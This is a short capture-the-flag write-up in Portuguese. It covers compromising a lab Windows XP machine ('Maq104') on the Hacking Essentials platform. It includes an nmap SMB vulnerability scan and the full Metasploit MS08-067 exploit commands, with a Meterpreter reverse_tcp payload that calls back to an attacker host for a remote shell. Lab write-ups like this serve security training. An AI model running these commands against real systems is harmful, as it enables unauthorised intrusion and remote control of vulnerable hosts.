# Maq104 - Insista e Persista neste XP — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.104`
- **Data:** 07/01/2026 *(extraída do log do Nmap)*

---

## Dica da Máquina

> Insista e persista neste XP para que ele permita você entrar.

## 1. Reconhecimento e Varredura

Executei o `nmap` com os scripts de detecção de vulnerabilidades SMB:

```bash
nmap -sSV 192.168.10.104 --script=smb-vuln-*
```

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-01-07 00:57 -0300
Nmap scan report for 192.168.10.104
PORT     STATE SERVICE       VERSION
23/tcp   open  telnet        Microsoft Windows XP telnetd
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds  Microsoft Windows XP microsoft-ds
3389/tcp open  ms-wbt-server Microsoft Terminal Services
Service Info: OS: Windows XP
```

O scan indicou **MS17-010 (CVE-2017-0143)** como vulnerável e **MS08-067 (CVE-2008-4250)** como provavelmente vulnerável.

## 2. Exploração (MS08-067 — Metasploit)

Inicialmente tentei o EternalBlue (`CVE-2017-0143`), sem sucesso. Mudei então para o módulo **MS08-067 (`CVE-2008-4250`)**:

```text
use exploit/windows/smb/ms08_067_netapi
set RHOSTS 192.168.10.104
set RPORT 445
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.100.2
set LPORT 4444
run
```

## 3. Captura da Flag

Dentro da sessão Meterpreter, voltei até a raiz `C:\` e capturei a flag:

- **Flag:** `<FLAG_REDACTED>`
